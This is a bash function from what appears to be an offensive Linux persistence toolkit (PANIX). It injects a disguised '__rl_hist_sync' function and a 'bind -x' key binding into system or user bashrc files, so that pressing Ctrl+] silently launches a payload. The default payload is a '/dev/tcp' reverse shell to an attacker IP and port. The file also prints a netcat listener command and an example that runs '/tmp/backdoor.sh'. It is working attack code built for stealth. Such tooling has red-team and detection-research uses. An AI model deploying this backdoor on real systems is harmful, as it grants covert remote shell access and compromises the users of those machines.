setup_inputrc() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local trigger_key='\C-]'
	local trigger_desc="Ctrl+]"

	# Readline INPUTRC key binding persistence.
	#
	# Injects a bash `bind -x` directive into the system or user bashrc
	# that binds a rarely-used key sequence to silently execute a payload.
	#
	# When the trigger key is pressed in any interactive bash session:
	#   - The payload fires in the background
	#   - No visible output appears
	#   - The current command line is preserved
	#   - The user notices nothing
	#
	# Default trigger: Ctrl+] (\C-]) — the "character-search-forward"
	# function that is virtually never used interactively.
	#
	# Root: injects into /etc/bash.bashrc (or /etc/bashrc on RHEL).
	# Non-root: injects into ~/.bashrc.
	#
	# Cross-distro: any system with bash.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_inputrc() {
		echo "Usage: ./panix.sh --inputrc [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --trigger <key>                    Readline key sequence (default: \\C-] i.e. Ctrl+])"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --trigger <key>                    Readline key sequence (default: \\C-] i.e. Ctrl+])"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--trigger )
				shift
				trigger_key="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (uses Ctrl+] as trigger):"
				echo "sudo ./panix.sh --inputrc --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --inputrc --custom --payload 'nohup /tmp/backdoor.sh > /dev/null 2>&1 &'"
				echo ""
				echo "Note: Only \\C-] (Ctrl+]) is recommended. Keys like Ctrl+R, Ctrl+X,"
				echo "and Ctrl+T have special readline roles and may not work reliably."
				exit 0
				;;
			--help|-h )
				usage_inputrc
				exit 0
				;;
			* )
				echo "Invalid option for --inputrc: $1"
				echo "Try './panix.sh --inputrc --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --inputrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --inputrc --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --inputrc --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --inputrc --help' for more information."
		exit 1
	fi

	# ================================================================
	# Resolve trigger key description for summary
	# ================================================================

	case "$trigger_key" in
		'\C-]'|'\\C-]') trigger_desc="Ctrl+]" ;;
		'\C-t'|'\\C-t') trigger_desc="Ctrl+T" ;;
		'\C-x\C-r'|'\\C-x\\C-r') trigger_desc="Ctrl+X Ctrl+R" ;;
		'\C-x\C-p'|'\\C-x\\C-p') trigger_desc="Ctrl+X Ctrl+P" ;;
		*) trigger_desc="$trigger_key" ;;
	esac

	# ================================================================
	# Step 1: Determine target file
	# ================================================================

	local is_root=0
	local target_file=""

	if check_root; then
		is_root=1
		# Debian/Ubuntu: /etc/bash.bashrc
		# RHEL/CentOS/Fedora: /etc/bashrc
		if [[ -f /etc/bash.bashrc ]]; then
			target_file="/etc/bash.bashrc"
		elif [[ -f /etc/bashrc ]]; then
			target_file="/etc/bashrc"
		else
			# Create it — Debian convention
			target_file="/etc/bash.bashrc"
		fi
	else
		target_file="${HOME}/.bashrc"
	fi

	echo "[*] Target file: $target_file"
	echo "[*] Trigger key: $trigger_desc ($trigger_key)"

	# ================================================================
	# Step 2: Check for existing injection
	# ================================================================

	if grep -q "PANIX_INPUTRC" "$target_file" 2>/dev/null; then
		echo "[!] Warning: PANIX inputrc injection already present in $target_file"
		echo "[!] Revert first with: ./panix.sh --revert inputrc"
		exit 1
	fi

	# ================================================================
	# Step 3: Back up and inject
	# ================================================================

	if [[ -f "$target_file" ]]; then
		cp "$target_file" "${target_file}.panix.bak"
		echo "[*] Backed up $target_file"
	fi

	# The injected block:
	#   - Defines a function with an innocuous name (__rl_hist_sync)
	#   - Rate-limits execution to once per 30 seconds
	#   - Binds the trigger key via bash's bind -x
	#   - bind -x executes the function SILENTLY — no output, current
	#     command line is preserved, user sees nothing
	#   - The 2>/dev/null on bind suppresses errors if sourced by non-bash
	cat >> "$target_file" << INPUTRC_EOF

# Readline history synchronization helper # PANIX_INPUTRC_START
__rl_hist_sync() {
    local _f="/tmp/.rl_hs.lock"
    local _c=30
    if [ -f "\$_f" ]; then
        local _l=\$(stat -c %Y "\$_f" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_c ]; then
            return 0
        fi
    fi
    touch "\$_f" 2>/dev/null
    ${payload} # PANIX
}
bind -x '"${trigger_key}": __rl_hist_sync' 2>/dev/null
# PANIX_INPUTRC_END
INPUTRC_EOF

	echo "[+] Injected readline key binding into $target_file"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Readline INPUTRC key binding persistence established!"
	echo "[*] Target file:    $target_file"
	echo "[*] Trigger key:    $trigger_desc ($trigger_key)"
	echo "[*] Function name:  __rl_hist_sync"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: press $trigger_desc in any interactive bash session."
	echo "[*] ONLY $trigger_desc is hooked — no other keys are affected."
	echo "[*] Execution is SILENT — no visible output, command line preserved."
	echo "[*] Rate-limited to once per 30 seconds."
	echo ""
	echo "[*] Activates in: any new interactive bash shell (SSH, terminal, 'bash')."
	echo "[*] Mechanism: bash 'bind -x' — executes shell command on key press"
	echo "[*]   without displaying anything or altering the current input line."
	echo "[*] To test: open a new bash shell, then press $trigger_desc."
	echo ""
	echo "[*] Note: Ctrl+C and Ctrl+Z cannot be intercepted — they are terminal"
	echo "[*]   signals (SIGINT/SIGTSTP) handled by the kernel's tty driver"
	echo "[*]   before readline sees the keystroke."
	echo "[*]   Ctrl+R (reverse-search) and Ctrl+X (prefix key) also cannot be"
	echo "[*]   reliably overridden due to special readline handling."
}
